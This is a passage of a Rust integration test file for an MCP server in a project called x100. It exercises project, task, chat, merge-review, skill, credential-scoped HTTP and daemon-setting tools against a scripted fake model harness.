#[path = "../../x100-sandbox/tests/common/available.rs"]
mod available;
#[path = "../../x100-proto/tests/common/old_daemon.rs"]
mod old_daemon;

use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::time::{Duration, Instant};

use rmcp::model::CallToolRequestParams;
use rmcp::service::RunningService;
use rmcp::{RoleClient, ServiceExt};
use serde_json::{Value, json};
use x100_client::{Client, Options};
use x100_core::settings::DaemonSetting;
use x100_proto::SetDaemonSetting;

const START: u64 = 1_794_387_600_000;
const WAIT: Duration = Duration::from_secs(60);

const SCRIPT: &str = r##"
[harness]
name = "fake-mcp"

[[model]]
model = "fake-one"
context_window = 200000
cache_lifetime_secs = 604800
efforts = ["low", "medium", "high", "max"]
price = { input = 1.0, output = 5.0 }

[[turn]]
when = { start_pack_contains = "NAME: Lead\n", input_contains = "Build the MCP demo" }
steps = [
  { text = "The builder wants a demo." },
  { text = "A demo it is. Setting it up." },
  { write = "specs/request.md", content = "# Request\n\n## Request\nWhat the builder asked for.\n" },
  { write = "specs/demo.md", content = "# Demo\n\n## BRD-1: The builder follows the work over MCP\n\n## BRD-4: Who approves a release\nRead the [release guide](https://example.org/guide).\n" },
  { run = "git add specs && (git diff --cached --quiet || git -c user.name=Lead -c user.email=lead@example.invalid commit -qm 'The specs')" },
  { call = { task = { raise = { title = "Build the MCP demo", ask = "Build the MCP demo.", attachments = [], specs = ["specs/request.md#request"] } } }, save = "requested" },
  { call = { task = { raise = { title = "Demo page", ask = "One page that says hello.", attachments = [], specs = ["specs/demo.md#brd-1"], size = 3 } } }, save = "page" },
  { call = { comment = { on = "{{page.task}}", text = "Start with the header." } } },
  { call = { ask = { text = "Blue or green?", header = "Colour", options = [{ label = "Blue", description = "Go with blue.", recommended = true }, { label = "Green", description = "Go with green." }] } } },
  { call = { wait = { task = "{{requested.task}}", progress = { note = "Waiting on the colour.", done = 10 } } } },
]

[[turn]]
when = { start_pack_contains = "NAME: Lead\n", input_contains = "Green." }
steps = [
  { call = { task = { search = { query = "demo" } } } },
  { text = "Green it is." },
]

[[turn]]
repeat = true
steps = [{ text = "noted" }]
"##;

const DEMO_SPEC: &str = "# Demo\n\n## BRD-1: The builder follows the work over MCP\n\n## BRD-4: Who approves a release\nRead the [release guide](https://example.org/guide).\n";

#[path = "../../x100d/tests/common/any_host.rs"]
mod any_host;
#[path = "../../x100d/tests/common/binary.rs"]
mod binary_helper;
#[path = "../../x100d/tests/common/commit.rs"]
mod commit;
#[path = "builder/inbox.rs"]
mod inbox;
use inbox::{mcp_waiting, terminal_waiting};
#[path = "builder/uploads.rs"]
mod uploads;
fn binary(name: &str) -> PathBuf {
    binary_helper::binary(name)
}

fn binary_of(name: &str, package: &str) -> PathBuf {
    let exe = std::env::current_exe().expect("the test's path");
    let dir = exe
        .parent()
        .and_then(Path::parent)
        .expect("target/<profile>/deps");
    let path = dir.join(name);
    assert!(
        path.exists(),
        "{name} binary not found in {}: run `cargo build -p {package}`",
        dir.display()
    );
    path
}

struct Daemon {
    dir: tempfile::TempDir,
    child: Child,
}

impl Daemon {
    fn start(script: &str) -> Daemon {
        let dir = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("a temporary directory");
        let scripts = dir.path().join("scripts");
        std::fs::create_dir_all(&scripts).expect("the scripts directory");
        std::fs::write(scripts.join("fake.toml"), script).expect("the script is written");
        let child = Daemon::spawn(dir.path());
        Daemon { dir, child }
    }

    fn spawn(dir: &Path) -> Child {
        let scripts = dir.join("scripts");
        Command::new(binary("x100d"))
            .arg("--data-dir")
            .arg(dir.join("data"))
            .arg("--projects-root")
            .arg(dir.join("projects"))
            .arg("--scripts-dir")
            .arg(&scripts)
            .arg("--fake-harness")
            .arg(binary("x100d-fake-harness"))
            .arg("--fake-clock")
            .arg(START.to_string())
            .env("X100_NO_KEYCHAIN", "1")
            .envs(x100_core::testing::NO_INTEGRATIONS)
            .stdin(Stdio::null())
            .spawn()
            .expect("x100d starts")
    }

    fn socket(&self) -> PathBuf {
        self.dir.path().join("data/x100d.sock")
    }

    fn stop(&mut self) {
        let _ = Command::new("kill")
            .args(["-TERM", &self.child.id().to_string()])
            .status();
        let status = self.child.wait().expect("the daemon is waited for");
        assert!(status.success(), "the daemon stopped with {status}");
    }

    fn start_again(&mut self) {
        self.child = Daemon::spawn(self.dir.path());
    }
}

impl Drop for Daemon {
    fn drop(&mut self) {
        if let Ok(Some(_)) = self.child.try_wait() {
            return;
        }
        let _ = Command::new("kill")
            .args(["-TERM", &self.child.id().to_string()])
            .status();
        let until = Instant::now() + Duration::from_secs(10);
        while Instant::now() < until {
            if let Ok(Some(_)) = self.child.try_wait() {
                return;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

type Mcp = RunningService<RoleClient, ()>;

async fn call(mcp: &Mcp, tool: &str, args: Value) -> String {
    let (text, is_error) = try_call(mcp, tool, args.clone()).await;
    assert!(!is_error, "{tool} {args} failed: {text}");
    text
}

async fn try_call(mcp: &Mcp, tool: &str, args: Value) -> (String, bool) {
    let Value::Object(args) = args else {
        panic!("arguments are an object")
    };
    let result = mcp
        .call_tool(CallToolRequestParams::new(tool.to_owned()).with_arguments(args))
        .await
        .unwrap_or_else(|e| panic!("{tool} was not answered: {e}"));
    let text = result
        .content
        .iter()
        .filter_map(|c| c.as_text().map(|t| t.text.clone()))
        .collect::<Vec<_>>()
        .join("\n");
    (text, result.is_error == Some(true))
}

fn id_in(text: &str, on: &str, prefix: &str) -> String {
    let line = text
        .lines()
        .find(|l| l.contains(on))
        .unwrap_or_else(|| panic!("no line with {on} in\n{text}"));
    line.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
        .find(|w| w.starts_with(prefix))
        .unwrap_or_else(|| panic!("no {prefix} id on {line}"))
        .to_owned()
}

fn after(text: &str) -> u64 {
    let at = text
        .rfind("after=")
        .expect("the answer says what to wait after")
        + 6;
    text[at..]
        .split(|c: char| !c.is_ascii_digit())
        .next()
        .and_then(|n| n.parse().ok())
        .expect("a sequence number")
}

async fn with_request(mcp: &Mcp, daemon: &Daemon, message: &str) -> String {
    let dir = daemon.dir.path().join("projects/fernleaf");
    commit::commit_files(
        &dir,
        &[("specs/request.md", commit::REQUEST)],
        "The request",
    );
    call(mcp, "send", json!({ "message": message })).await
}

struct Session {
    daemon: Daemon,
    server: tokio::process::Child,
    mcp: Mcp,
}

async fn session(script: &str) -> Session {
    let daemon = Daemon::start(script);
    let mut options = Options::new(daemon.socket(), "test");
    options.startup_timeout = WAIT;
    let setup = Client::connect(options).await.expect("the daemon answers");
    setup
        .request(SetDaemonSetting {
            setting: DaemonSetting::DefaultWaitDeadline(Duration::from_secs(7 * 86_400)),
        })
        .await
        .expect("the setting is taken");
    any_host::on_any_host(&setup).await;

    let (server, mcp) = serve(&daemon.socket()).await;
    Session {
        daemon,
        server,
        mcp,
    }
}

async fn serve(socket: &Path) -> (tokio::process::Child, Mcp) {
    let mut server = tokio::process::Command::new(env!("CARGO_BIN_EXE_x100-mcp"))
        .arg("--socket")
        .arg(socket)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .kill_on_drop(true)
        .spawn()
        .expect("x100-mcp starts");
    let io = (
        server.stdout.take().expect("its stdout"),
        server.stdin.take().expect("its stdin"),
    );
    let mcp: Mcp = ().serve(io).await.expect("the server initializes");
    (server, mcp)
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_test_daemon_does_not_wait_for_the_host_to_have_memory_and_disk_free() {
    let Session {
        daemon,
        mut server,
        mcp,
    } = session(SCRIPT).await;
    let client = Client::connect(Options::new(daemon.socket(), "room-test"))
        .await
        .unwrap();
    any_host::waits_for_no_room(&client).await;
    mcp.cancel().await.expect("the session ends");
    let _ = server.wait().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_builder_adds_edits_and_removes_an_environment_http_capability() {
    let Session {
        daemon,
        mut server,
        mcp,
    } = session(SCRIPT).await;
    let created = call(
        &mcp,
        "new_project",
        json!({ "kind": "new", "name": "Environment HTTP" }),
    )
    .await;
    let project = id_in(&created, "Created project", "prj_");
    let project_id: x100_core::id::ProjectId = project.parse().unwrap();
    let environment = x100_core::id::EnvironmentId::local();
    let client = Client::connect(Options::new(daemon.socket(), "environment-http-test"))
        .await
        .unwrap();
    let authority = "app.example.test";
    let reference = client
        .request(x100_proto::AddCredential {
            name: "test reference".into(),
            value: x100_proto::Secret::new("test-credential-for-builder-env-http"),
            scope: x100_core::credential::CredentialScope {
                hosts: [authority.into()].into(),
                commands: Default::default(),
                projects: x100_core::credential::Projects::Only([project_id].into()),
            },
            vault: x100_core::credential::VaultScope::Project(project_id),
        })
        .await
        .unwrap()
        .credential;
    let mut config = json!({
        "base_url": format!("https://{authority}"),
        "credential": reference,
        "auth_header_template": {"name":"authorization","template":"Bearer {credential}"},
        "allowed_paths": ["/api"],
    });
    call(
        &mcp,
        "set_environment_http",
        json!({
            "project": project, "environment": environment, "capability": config,
        }),
    )
    .await;
    client
        .wait_for(WAIT, |s| {
            let p = s.projects.get(&project_id)?;
            (p.environment(environment)?.http.as_ref()?.config.credential == Some(reference))
                .then_some(())
        })
        .await
        .unwrap();
    let listed = call(&mcp, "environments", json!({"project": project})).await;
    assert!(listed.contains(&reference.to_string()) && listed.contains("/api"));
    assert!(!listed.contains("test-credential-for-builder-env-http"));

    config["allowed_paths"] = json!(["/v2"]);
    call(
        &mcp,
        "set_environment_http",
        json!({
            "project": project, "environment": environment, "capability": config,
        }),
    )
    .await;
    client
        .wait_for(WAIT, |s| {
            let p = s.projects.get(&project_id)?;
            let config = &p.environment(environment)?.http.as_ref()?.config;
            (config.allowed_paths.as_deref()? == ["/v2"]).then_some(())
        })
        .await
        .unwrap();
    assert!(
        call(&mcp, "environments", json!({"project": project}))
            .await
            .contains("/v2")
    );

    call(
        &mcp,
        "remove_environment_http",
        json!({"project": project, "environment": environment}),
    )
    .await;
    client
        .wait_for(WAIT, |s| {
            let p = s.projects.get(&project_id)?;
            p.environment(environment)?.http.is_none().then_some(())
        })
        .await
        .unwrap();
    let listed = call(&mcp, "environments", json!({"project": project})).await;
    let listed: Vec<Value> = serde_json::from_str(&listed).unwrap();
    assert!(listed.iter().all(|env| env.get("http").is_none()));
    mcp.cancel().await.unwrap();
    let _ = server.wait().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_builder_runs_a_project_over_mcp() {
    let Session {
        daemon,
        mut server,
        mcp,
    } = session(SCRIPT).await;
    let info = mcp.peer_info().expect("the server says who it is");
    assert_eq!(
        info.server_info.as_ref().map(|i| i.name.as_str()),
        Some("x100")
    );
    let tools = mcp.list_all_tools().await.expect("the tools are listed");
    for name in [
        "new_project",
        "send",
        "wait",
        "inbox",
        "decide",
        "review_merge",
    ] {
        assert!(tools.iter().any(|t| t.name == name), "no {name} tool");
    }

    assert!(
        call(&mcp, "projects", json!({}))
            .await
            .contains("No projects yet")
    );
    let folder = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap();
    std::fs::write(folder.path().join("README.md"), "A demo.\n").unwrap();
    std::fs::create_dir(folder.path().join("specs")).unwrap();
    std::fs::write(folder.path().join("specs/demo.md"), DEMO_SPEC).unwrap();
    let dir = folder.path().canonicalize().unwrap().display().to_string();
    let created = call(
        &mcp,
        "new_project",
        json!({ "kind":"local", "path": dir, "name": "Demo Tool" }),
    )
    .await;
    assert!(created.contains("The project is ready"), "{created}");
    let project = id_in(&created, "Created project", "prj_");
    let listed = call(&mcp, "projects", json!({})).await;
    assert!(
        listed.contains(&project) && listed.contains(&dir) && listed.contains("Demo Tool"),
        "{listed}"
    );
    assert!(listed.contains("idle"), "{listed}");

    let sent = call(&mcp, "send", json!({ "message": "Build the MCP demo" })).await;
    assert!(sent.starts_with("Sent msg_"), "{sent}");
    let answer = call(
        &mcp,
        "wait",
        json!({ "after": after(&sent), "until": "chat" }),
    )
    .await;
    assert!(answer.contains("lead msg_"), "{answer}");
    assert!(answer.contains("Blue or green?"), "{answer}");
    wait_for_since(&mcp, "chat", "Setting it up.", after(&sent)).await;
    let question = call(
        &mcp,
        "wait",
        json!({ "until": "inbox", "after": after(&sent) }),
    )
    .await;
    assert!(
        question.contains("The project lead asks: Blue or green?"),
        "{question}"
    );
    assert!(question.contains("settle with `send`"), "{question}");

    for args in [
        json!({ "until": "inbox", "timeout_secs": 0 }),
        json!({ "after": after(&question), "timeout_secs": 0 }),
    ] {
        let unchanged = call(&mcp, "wait", args).await;
        assert!(unchanged.contains("No new inbox items."), "{unchanged}");
        assert!(
            !unchanged.contains("The project lead asks: Blue or green?"),
            "{unchanged}"
        );
    }

    let settings = call(&mcp, "settings", json!({ "project": project })).await;
    assert!(settings.contains(&dir), "{settings}");

    let chat = call(&mcp, "chat", json!({ "project": project })).await;
    let asked_for = |l: &str| l.contains("you msg_") && l.ends_with("Build the MCP demo");
    assert!(chat.lines().any(asked_for), "{chat}");
    id_in(&chat, "The builder wants a demo.", "msg_");
    assert!(chat.contains("Setting it up."), "{chat}");
    let asked = id_in(&chat, ": Colour", "msg_");
    let tagged = |l: &str| l.contains(&asked) && l.contains("open question");
    assert!(chat.lines().any(tagged), "{chat}");
    let tasks = call(&mcp, "tasks", json!({})).await;
    assert!(tasks.contains("[Epic]"), "{tasks}");
    let page = id_in(&tasks, "Demo page", "tsk_");
    let found = call(&mcp, "tasks", json!({ "query": "DEMO page" })).await;
    assert!(found.contains(&page), "{found}");
    assert!(
        found.contains("T-"),
        "the roadmap number leads each line: {found}"
    );
    assert!(found.trim_end().ends_with("matches."), "{found}");
    let none = call(
        &mcp,
        "tasks",
        json!({ "query": "demo page", "status": ["cancelled"] }),
    )
    .await;
    assert_eq!(none, "No tasks match.", "{none}");
    let (refused, is_error) = try_call(&mcp, "tasks", json!({ "status": ["soon"] })).await;
    assert!(is_error, "{refused}");
    assert!(
        refused.contains("not a task filter") && refused.contains("`soon`"),
        "{refused}"
    );
    assert!(
        refused.contains("`in_review`"),
        "the states it takes: {refused}"
    );
    let over = call(&mcp, "tasks_over_time", json!({ "range": "24h" })).await;
    assert!(
        over.starts_with("Tasks over 24h, in buckets of 60 minutes"),
        "{over}"
    );
    let bars: Vec<&str> = over.lines().skip(1).collect();
    assert_eq!(bars.len(), 24, "{over}");
    let opened = tasks
        .lines()
        .filter(|l| l.trim_start().starts_with("T-"))
        .count();
    assert!(
        bars[23].contains(&format!("  {opened} tasks")),
        "{opened} tasks in the last bar: {over}"
    );
    let line = tasks
        .lines()
        .find(|l| l.contains("Demo page"))
        .expect("the task is listed");
    assert!(line.contains(" · Demo page · S3"), "{line}");
    let found_line = found.lines().find(|l| l.contains("Demo page")).unwrap();
    assert!(found_line.contains("Demo page  [S3]"), "{found_line}");
    let task = call(&mcp, "task", json!({ "task": page })).await;
    assert!(
        task.contains("Priority: normal · Size: 3 (Medium)\n"),
        "{task}"
    );
    assert!(
        task.contains("set the size to 3 (Medium): set when raised"),
        "{task}"
    );
    let set = call(
        &mcp,
        "set_task_size",
        json!({ "task": page, "size": 5, "why": "It needs a design pass first." }),
    )
    .await;
    assert_eq!(set, format!("Set the size of {page} to 5 (Very complex)."));
    let task = call(&mcp, "task", json!({ "task": page })).await;
    assert!(
        task.contains("Priority: normal · Size: 5 (Very complex)\n"),
        "{task}"
    );
    assert!(
        task.contains(
            "You: changed the size from 3 (Medium) to 5 (Very complex): It needs a design \
             pass first."
        ),
        "{task}"
    );
    let tasks = call(&mcp, "tasks", json!({})).await;
    assert!(tasks.contains(" · Demo page · S5"), "{tasks}");
    let (refused, is_error) = try_call(
        &mcp,
        "set_task_size",
        json!({ "task": page, "size": 6, "why": "Too big." }),
    )
    .await;
    assert!(is_error, "{refused}");
    assert!(
        refused.contains("6 is not a size: a size is a whole number from 1 to 5. The scale:"),
        "{refused}"
    );
    let (refused, is_error) = try_call(
        &mcp,
        "set_task_size",
        json!({ "task": page, "size": 5, "why": "Same." }),
    )
    .await;
    assert!(is_error, "{refused}");
    assert!(
        refused.contains("already has size 5 (Very complex): nothing to change"),
        "{refused}"
    );
    assert!(task.contains("asked: Demo page"), "{task}");
    assert!(task.contains("One page that says hello."), "{task}");
    assert!(task.contains("Lead: Start with the header."), "{task}");
    assert!(
        task.contains("Posts, to answer with `post` in_reply_to:"),
        "{task}"
    );
    let specs = call(&mcp, "specs", json!({})).await;
    assert!(specs.contains("\nspecs/demo.md\n"), "{specs}");
    assert!(
        specs.contains(
            "BRD-1: The builder follows the work over MCP \
             `specs/demo.md#brd-1-the-builder-follows-the-work-over-mcp` · linked by T-002"
        ),
        "{specs}"
    );
    assert!(
        specs.contains(
            "BRD-4: Who approves a release `specs/demo.md#brd-4-who-approves-a-release`\n"
        ),
        "{specs}"
    );
    let demo = call(&mcp, "specs", json!({ "path": "specs/demo.md" })).await;
    assert!(demo.ends_with(DEMO_SPEC.trim_end()), "{demo}");
    let posted = call(
        &mcp,
        "post",
        json!({ "to": page, "text": "Keep it to one screen." }),
    )
    .await;
    assert!(posted.starts_with("Posted cmt_"), "{posted}");
    for (since, holds_the_post) in [(after(&posted) - 1, true), (after(&posted), false)] {
        let log = call(&mcp, "log", json!({ "after": since, "raw": true })).await;
        assert_eq!(
            log.contains("Keep it to one screen."),
            holds_the_post,
            "after {since}: {log}"
        );
    }

    let changed = call(
        &mcp,
        "change_setting",
        json!({ "change": { "ask_me_about": "every_decision" } }),
    )
    .await;
    assert!(
        changed.contains("{\"ask_me_about\": \"every_decision\"}"),
        "{changed}"
    );

    let answered = call(&mcp, "send", json!({ "message": "Green." })).await;
    assert!(
        answered.contains(&format!("answering {asked}")),
        "{answered}"
    );

    let held = call(&mcp, "wait", json!({ "until": "inbox" })).await;
    assert!(held.contains("Held action"), "{held}");
    let action = id_in(&held, "action=act_", "act_");
    let decided = call(&mcp, "decide", json!({ "action": action, "approve": true })).await;
    assert!(
        decided.starts_with(&format!("Approved {action}: Lead wants to")),
        "{decided}"
    );
    wait_for_since(&mcp, "chat", "Green it is.", after(&answered)).await;

    let inbox = call(&mcp, "inbox", json!({})).await;
    assert!(!inbox.contains("Question"), "{inbox}");
    assert!(!inbox.contains("Held action"), "{inbox}");

    let team = call(&mcp, "team", json!({})).await;
    let first = team.lines().next().unwrap_or_default();
    assert!(first.contains(" · Lead agt_"), "{team}");
    assert!(!first.starts_with(' '), "{team}");
    let log = call(&mcp, "log", json!({ "last": 20 })).await;
    assert!(log.contains("Next: `log` after="), "{log}");
    let raw = call(&mcp, "log", json!({ "after": 0, "raw": true })).await;
    assert!(raw.lines().any(|line| line.starts_with('#')), "{raw}");
    let summary = call(&mcp, "wait", json!({ "after": 0, "timeout_secs": 0 })).await;
    assert!(
        summary.contains("Log: ") && summary.contains("changed outcomes"),
        "{summary}"
    );
    assert!(
        !summary.contains("Raw log:")
            && summary
                .split("Log:")
                .nth(1)
                .unwrap()
                .lines()
                .all(|line| !line.starts_with('#')),
        "{summary}"
    );
    let audit = call(
        &mcp,
        "wait",
        json!({ "after": 0, "timeout_secs": 0, "raw": true }),
    )
    .await;
    assert!(
        audit.contains("Raw log:") && audit.lines().any(|line| line.starts_with('#')),
        "{audit}"
    );
    let thread = call(
        &mcp,
        "thread",
        json!({ "thread_kind": "run", "kind": "tool" }),
    )
    .await;
    assert!(thread.contains("search"), "{thread}");

    let tools = mcp.list_all_tools().await.expect("tool list");
    assert!(
        tools
            .iter()
            .all(|t| t.name != "memory" && t.name != "activity" && t.name != "comment"),
        "removed builder tools must not exist"
    );
    let skills = call(&mcp, "skills", json!({})).await;
    for builtin in [
        "brand-kit",
        "brand-voice",
        "build-and-verify",
        "design",
        "executive-summary",
    ] {
        assert!(skills.contains(builtin), "missing {builtin} in:\n{skills}");
    }
    assert!(skills.contains("/x100/skills/brand-kit"), "{skills}");

    let design = call(&mcp, "read_skill", json!({ "name": "design" })).await;
    assert!(design.contains("name: design"), "{design}");

    let wrote = call(
        &mcp,
        "write_skill",
        json!({
            "name": "design",
            "scope": "project",
            "text": "---\nname: design\ndescription: Project design.\n---\n\nProject override.\n",
        }),
    )
    .await;
    assert!(wrote.contains("version 2 at commit "), "{wrote}");
    let rev = wrote
        .split("at commit ")
        .nth(1)
        .unwrap()
        .trim_end_matches('.')
        .to_owned();

    let after = call(&mcp, "skills", json!({})).await;
    assert!(after.contains("shadows library"), "{after}");

    let (conflict, is_err) = try_call(
        &mcp,
        "write_skill",
        json!({
            "name": "design",
            "scope": "project",
            "text": "---\nname: design\ndescription: Stale.\n---\n\nStale.\n",
        }),
    )
    .await;
    assert!(is_err && conflict.contains("base_revision"), "{conflict}");

    let updated = call(
        &mcp,
        "write_skill",
        json!({
            "name": "design",
            "scope": "project",
            "base_revision": rev,
            "text": "---\nname: design\ndescription: Project design v3.\n---\n\nUpdated override.\n",
        }),
    )
    .await;
    assert!(updated.contains("version 3 at commit "), "{updated}");
    let read_back = call(&mcp, "read_skill", json!({ "name": "design" })).await;
    assert!(read_back.contains("Updated override."), "{read_back}");

    let (refused, is_error) = try_call(&mcp, "task", json!({ "task": "T-999" })).await;
    assert!(is_error);
    assert_eq!(refused, "no task T-999 in this project");

    mcp.cancel().await.expect("the session ends");
    let _ = server.wait().await;
    drop(daemon);
    drop(folder);
}

async fn wait_for_since(mcp: &Mcp, until: &str, needle: &str, mut after: u64) -> String {
    let deadline = Instant::now() + 2 * WAIT;
    loop {
        let args = json!({
            "until": until,
            "timeout_secs": 10,
            "raw": until == "event",
            "after": after,
        });
        let text = call(mcp, "wait", args).await;
        if text.contains(needle) {
            return text;
        }
        assert!(
            Instant::now() < deadline,
            "{needle} was never reported; the last wait said\n{text}"
        );
        after = self::after(&text);
    }
}

async fn review_question(mcp: &Mcp, since: u64) -> String {
    let chat = wait_for_since(
        mcp,
        "chat",
        "Are the merge review and check settings ready?",
        since,
    )
    .await;
    assert!(chat.contains("Go ahead"), "{chat}");
    id_in(&chat, "open question", "msg_")
}

async fn approve_setup(mcp: &Mcp, asked: &str) -> u64 {
    let go = call(mcp, "send", json!({ "choice": 1 })).await;
    assert!(go.starts_with("Sent msg_"), "{go}");
    assert!(go.contains(&format!("answering {asked}")), "{go}");
    after(&go)
}

const REVIEW: &str = include_str!("../../x100-app/screenshots/review.toml");

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_merge_is_read_commented_on_sent_back_and_approved_over_mcp() {
    let Session {
        daemon,
        mut server,
        mcp,
    } = session(REVIEW).await;
    call(
        &mcp,
        "new_project",
        json!({ "kind":"new", "name":"Fernleaf" }),
    )
    .await;
    let sent = with_request(&mcp, &daemon, "Ship the Fernleaf site").await;
    assert!(sent.starts_with("Sent msg_"), "{sent}");
    let asked = review_question(&mcp, after(&sent)).await;
    let listed = call(&mcp, "projects", json!({})).await;
    assert!(listed.contains("Fernleaf"), "{listed}");
    let project = id_in(&listed, "Fernleaf", "prj_");
    let settings = call(&mcp, "settings", json!({ "project": project })).await;
    assert!(settings.contains("Fernleaf · folder"), "{settings}");
    assert!(!settings.contains("The team waits"), "{settings}");
    assert!(
        settings.contains(
            "Agents review: The finished work  change {\"agents_review\": \"finished_work\"}"
        ),
        "{settings}"
    );
    let every = call(
        &mcp,
        "change_setting",
        json!({ "change": { "agents_review": "every_part" } }),
    )
    .await;
    assert!(every.contains("Agents review: Every part"), "{every}");
    call(
        &mcp,
        "change_setting",
        json!({ "change": { "merge_review": true } }),
    )
    .await;
    let checked = call(
        &mcp,
        "change_setting",
        json!({ "change": { "check": {
            "command": "echo 'test result: ok. 1 passed'",
            "dir": "",
            "limit": { "secs": 600, "nanos": 0 },
            "network": false,
        } } }),
    )
    .await;
    assert!(
        checked.contains("echo 'test result: ok. 1 passed'"),
        "{checked}"
    );
    let approved_at = approve_setup(&mcp, &asked).await;

    let waiting = wait_for_since(&mcp, "inbox", "Merge to review", approved_at).await;
    assert!(
        waiting.contains("The work on \u{201c}Write the page\u{201d} waits for your review"),
        "{waiting}"
    );
    let task = id_in(&waiting, "verdict=approve", "tsk_");
    let read = call(&mcp, "task", json!({ "task": task })).await;
    assert!(
        read.contains("Merge: Waits for your review to merge into main."),
        "{read}"
    );
    let diff = call(&mcp, "merge_diff", json!({ "task": task })).await;
    assert!(diff.contains("=== site.html (added"), "{diff}");
    assert!(diff.contains("+    9   <h1>Fernleaf</h1>"), "{diff}");

    let commented = call(
        &mcp,
        "post",
        json!({ "to": task, "text": "Name the farm in full.", "file": "site.html", "line": 9 }),
    )
    .await;
    assert!(
        commented.contains("on site.html, line 9 of the merge"),
        "{commented}"
    );
    wait_for_since(
        &mcp,
        "event",
        "Agreed: I will name the farm in full.",
        after(&commented),
    )
    .await;
    let diff = call(&mcp, "merge_diff", json!({ "task": task })).await;
    assert!(diff.contains(">> You: Name the farm in full."), "{diff}");

    let sent_back = call(
        &mcp,
        "review_merge",
        json!({ "task": task, "verdict": "send_back", "note": "See my comment." }),
    )
    .await;
    assert!(sent_back.starts_with("Sent the merge of"), "{sent_back}");
    let deadline = Instant::now() + 2 * WAIT;
    let mut seen = call(&mcp, "wait", json!({ "timeout_secs": 1 })).await;
    loop {
        let (diff, refused) = try_call(&mcp, "merge_diff", json!({ "task": task })).await;
        let read = call(&mcp, "task", json!({ "task": task })).await;
        if !refused
            && diff.contains("+    9   <h1>Fernleaf Farms</h1>")
            && read.contains("Merge: Waits for your review")
        {
            assert!(diff.contains("on line 9 of an earlier version"), "{diff}");
            break;
        }
        assert!(
            Instant::now() < deadline,
            "the new merge never came to be reviewed; the diff reads\n{diff}\nand the task\n{read}"
        );
        seen = call(
            &mcp,
            "wait",
            json!({ "after": after(&seen), "timeout_secs": 10 }),
        )
        .await;
    }

    let approved = call(
        &mcp,
        "review_merge",
        json!({ "task": task, "verdict": "approve" }),
    )
    .await;
    assert!(approved.contains("it lands"), "{approved}");
    let (refused, is_error) = try_call(
        &mcp,
        "review_merge",
        json!({ "task": task, "verdict": "approve" }),
    )
    .await;
    assert!(is_error, "{refused}");
    let deadline = Instant::now() + WAIT;
    loop {
        let tasks = call(&mcp, "tasks", json!({})).await;
        if tasks.contains("Done · Ship the Fernleaf site") {
            break;
        }
        assert!(Instant::now() < deadline, "the work never landed:\n{tasks}");
        call(&mcp, "wait", json!({ "until": "idle", "timeout_secs": 5 })).await;
    }
    let log = call(&mcp, "log", json!({ "last": 500 })).await;
    assert!(log.contains("The builder approved"), "{log}");

    mcp.cancel().await.expect("the session ends");
    let _ = server.wait().await;
    drop(daemon);
}

async fn bare_session() -> Session {
    let daemon = Daemon::start(SCRIPT);
    let mut options = Options::new(daemon.socket(), "test");
    options.startup_timeout = WAIT;
    Client::connect(options).await.expect("the daemon answers");
    let mut server = tokio::process::Command::new(env!("CARGO_BIN_EXE_x100-mcp"))
        .arg("--socket")
        .arg(daemon.socket())
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .kill_on_drop(true)
        .spawn()
        .expect("x100-mcp starts");
    let io = (
        server.stdout.take().expect("its stdout"),
        server.stdin.take().expect("its stdin"),
    );
    let mcp: Mcp = ().serve(io).await.expect("the server initializes");
    Session {
        daemon,
        server,
        mcp,
    }
}

fn settings_changed(daemon: &mut Daemon) -> Vec<(x100_core::party::Actor, DaemonSetting)> {
    let _ = Command::new("kill")
        .args(["-TERM", &daemon.child.id().to_string()])
        .status();
    let _ = daemon.child.wait();
    let clock = std::sync::Arc::new(x100_core::time::FakeClock::new(
        x100_core::time::Timestamp::from_millis(START),
    ));
    let log = x100_store::open_daemon_log(&daemon.dir.path().join("data"), clock)
        .expect("the daemon's log opens once it has stopped");
    log.read_after(None, usize::MAX)
        .expect("the daemon's log reads")
        .into_iter()
        .filter_map(|e| match e.event {
            x100_core::event::DaemonEvent::SettingChanged(s) => Some((e.by, s)),
            _ => None,
        })
        .collect()
}

fn line_of(text: &str, field: x100_client::daemon_settings::Field) -> String {
    text.lines()
        .find(|l| l.starts_with(&format!("{}:", field.label())))
        .unwrap_or_else(|| panic!("no line for {}\n{text}", field.label()))
        .to_owned()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_daemons_settings_are_read_and_changed_over_mcp() {
    use x100_client::daemon_settings::{Field, Group, decision, rows};
    let Session {
        mut daemon,
        server: _server,
        mcp,
    } = bare_session().await;

    let text = call(&mcp, "daemon_settings", json!({})).await;
    let defaults = x100_core::settings::DaemonSettings::new_daemon();
    for row in rows(&defaults) {
        let f = row.field;
        assert!(
            text.contains(&format!(
                "{}: {} ({})",
                f.label(),
                row.now,
                row.default_words()
            )),
            "{f:?}\n{text}"
        );
        assert!(text.contains(f.about()), "{f:?}'s meaning\n{text}");
        assert!(
            text.contains(&format!("change_daemon_setting name={}", f.name())),
            "{f:?}'s change\n{text}"
        );
    }
    assert_eq!(Field::ALL.len(), 31);
    for group in Group::ALL {
        assert!(text.contains(&format!("## {}", group.title())), "{text}");
    }
    assert!(
        text.contains(&format!(
            "{}: {}",
            decision::LABEL,
            decision::shown(&defaults)
        )),
        "{text}"
    );
    assert!(!text.contains("crd_"), "no credential is shown: {text}");
    assert_eq!(
        line_of(&text, Field::TerminalConnectionsPerLogin),
        "Terminal connections per login: 4 (the default)"
    );

    let changed = call(
        &mcp,
        "change_daemon_setting",
        json!({ "name": "terminal_connections_per_login", "value": "6" }),
    )
    .await;
    assert!(
        changed.contains("Terminal connections per login: 6 (default 4)"),
        "{changed}"
    );
    let text = call(&mcp, "daemon_settings", json!({})).await;
    assert_eq!(
        line_of(&text, Field::TerminalConnectionsPerLogin),
        "Terminal connections per login: 6 (default 4)"
    );

    let (why, refused) = try_call(
        &mcp,
        "change_daemon_setting",
